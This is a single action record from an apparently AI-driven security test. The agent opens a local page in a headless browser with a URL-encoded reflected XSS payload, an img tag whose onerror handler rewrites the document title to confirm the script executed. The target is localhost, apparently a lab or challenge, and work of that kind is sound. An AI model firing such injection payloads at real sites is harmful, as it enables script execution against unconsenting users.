# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 无X server，切换headless模式用title变体验证执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, headless mode, check if page loads then eval document.title","directly_call_identifier":"open_xss_headless_title_payload","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":15,"url":"http://127.0.0.1:32826/page?name=%3Cimg%20src%3Dx%20onerror%3Ddocument.title%3D%22XSS_executed_OK%22%3E"},"human_readable_thought":"无X server，切换headless模式用title变体验证执行"}
```

